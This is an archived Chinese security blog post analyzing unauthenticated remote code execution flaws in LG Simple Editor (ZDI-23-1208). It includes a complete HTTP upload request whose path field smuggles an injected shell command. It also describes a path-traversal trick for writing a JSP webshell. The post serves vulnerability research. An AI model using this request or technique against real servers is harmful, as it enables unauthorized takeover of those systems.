---
title: LG Simple Editor 的几个RCE漏洞 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/lg-simple-editor-rce
published_at: '2023-09-09'
archived_at: '2026-12-29'
category: 04-vuln-research
tags:
- CVE
- RCE
summary: LG是一家专门搞LED的公司，旗下有一些产品，这次看的是zdi爆出来的LG Simple Editor，公网数量虽然不多，但是漏洞是未授权RCE。
license: 版权归原作者所有
content_hash: sha256:faa2b0c4ad3841162d4a8b626b88055ac54736038fe999fdd0972d80475b9cf7
---

> **原文标题**：LG Simple Editor 的几个RCE漏洞 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/lg-simple-editor-rce>
> **发布日期**：2023-09-09 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)

# LG Simple Editor 的几个RCE漏洞

LG是一家专门搞LED的公司，旗下有一些产品，这次看的是zdi爆出来的LG Simple Editor，公网数量虽然不多，但是漏洞是未授权RCE。

Y4er2023年9月9日更新于 2023年12月8日2 分钟阅读

[#CVE](/tags/CVE/)[#RCE](/tags/RCE/)

文章目录

[分析](#分析)[另一个rce](#另一个rce)[后记](#后记)

LG是一家专门搞LED的公司，旗下有一些产品，这次看的是zdi爆出来的LG Simple Editor，公网数量虽然不多，但是漏洞是未授权RCE。

<https://www.zerodayinitiative.com/advisories/ZDI-23-1208/>

## 分析

com.lge.simpleeditor.content.controller.ImageManagerRestController#uploadVideo

漏洞很简单

com.lge.simpleeditor.content.service.CanvasServiceImpl#readVideoInfo 存在拼接

![image.png](./images/01.webp)

最终cmd使用filePath拼接为

```
MediaInfo --Inform=General;%Duration% -f  "C:/LG Simple Editor/server/webapps/simpleeditor/sessions/1.mp4" > "C:/LG Simple Editor/server/webapps/simpleeditor/sessions/1.mp4.ini"
```

用双引号包裹了，然后用cmd /c 启动

![image.png](./images/02.webp)

那也就是说只要能在cmd变量里逃逸出双引号就行

直接使用双引号闭合发现报错

![image.png](./images/03.webp)

想起来在Windows里不能出现特殊字符串作为文件夹/文件的名字，于是改为`\"/../`，通过这种方式闭合双引号之后，再用`../`跳级目录，这样就不会出现报错了。

构造请求包如下

```http
POST /simpleeditor/imageManager/uploadVideo.do HTTP/1.1
Host: 172.16.1.179:8080
Content-Length: 770
Accept: */*
DNT: 1
X-Requested-With: XMLHttpRequest
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryyb6VMLBDGWBAjiJA
Origin: http://172.16.1.179:8080
Referer: http://172.16.1.179:8080/simpleeditor/index.do
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7,ga;q=0.6
Connection: close

------WebKitFormBoundaryyb6VMLBDGWBAjiJA
Content-Disposition: form-data; name="uploadFile"; filename="1.mp4"
Content-Type: video/mp4

1
------WebKitFormBoundaryyb6VMLBDGWBAjiJA
Content-Disposition: form-data; name="uploadPath"

/sessions\"&ping localhost -nc 1&\..\..\..\
------WebKitFormBoundaryyb6VMLBDGWBAjiJA
Content-Disposition: form-data; name="uploadFile_x"

-1000
------WebKitFormBoundaryyb6VMLBDGWBAjiJA
Content-Disposition: form-data; name="uploadFile_y"

-1000
------WebKitFormBoundaryyb6VMLBDGWBAjiJA
Content-Disposition: form-data; name="uploadFile_width"

1064
------WebKitFormBoundaryyb6VMLBDGWBAjiJA
Content-Disposition: form-data; name="uploadFile_height"

599
------WebKitFormBoundaryyb6VMLBDGWBAjiJA--
```

注入的命令如下

![image.png](./images/04.webp)

弹

![image.png](./images/05.webp)

## 另一个rce

仔细看了看功能点，发现可以跨目录任意文件上传

![image.png](./images/06.webp)

文件路径由1标的originalFilePath决定，而1标取决于2标的uploadPath和fileName变量，uploadPath在4标从http请求中获取，这里可以跨目录，而fileName在3标中如果文件名中有`.`才会判断后缀，那么可以将`uploadPath`赋值为`/js/1.`，而fileName直接给一个`jsp`文件名，这样拼接成一个`/js/1.jsp`的originalFilePath路径。

这样就能写一个jsp shell了。

![image.png](./images/07.webp)

如图

![image.png](./images/08.webp)

shell路径在

## 后记

看了zdi爆了一堆这个产品的洞，看了看都是简单洞，没必要写了。

文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。

[← 上一篇**CVE-2023-42793 JetBrains TeamCity 权限绕过**](/posts/cve-2023-42793-jetbrains-teamcity-auth-bypass-rce/)

[下一篇 →**devtunnel 微软的隧道工具**](/posts/devtunnel-the-tunneling-tool-of-microsoft/)

Continue reading

## 相关文章

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年9月26日1 分钟阅读

## [CVE-2023-42793 JetBrains TeamCity 权限绕过](/posts/cve-2023-42793-jetbrains-teamcity-auth-bypass-rce/)

唯一作用就是从RequestInterceptors对象中拿到myPreHandlingDisabled字段值，然后移除掉//RPC2。

[#TeamCity](/tags/TeamCity/)[#JetBrains](/tags/JetBrains/)[#CVE](/tags/CVE/)[#RCE](/tags/RCE/)

[→](/posts/cve-2023-42793-jetbrains-teamcity-auth-bypass-rce/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年8月29日8 分钟阅读

## [CVE-2023-39476 Inductive Automation Ignition JavaSerializationCodec Deserialization RCE](/posts/cve-2023-394760-inductive-automation-ignition-javaserializationcodec-deserialization-rce/)

根据公告来看 未授权，反序列化点在JavaSerializationCodec，漏洞比较特殊，可能是设计问题，找找吧。

[#CVE](/tags/CVE/)[#Ignition](/tags/Ignition/)[#RCE](/tags/RCE/)[#Deserialization](/tags/Deserialization/)

[→](/posts/cve-2023-394760-inductive-automation-ignition-javaserializationcodec-deserialization-rce/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年7月28日1 分钟阅读

## [CVE-2023-37895: Apache Jackrabbit RMI RCE](/posts/cve-2023-37895-apache-jackrabbit-rmi-rce/)

关键是怎么利用呢？根据文档 用JcrUtils拿可以拿到Repository，给定http url拿到的是URLRemoteRepository。

[#CVE](/tags/CVE/)[#RCE](/tags/RCE/)[#RMI](/tags/RMI/)[#Jackrabbit](/tags/Jackrabbit/)

[→](/posts/cve-2023-37895-apache-jackrabbit-rmi-rce/)
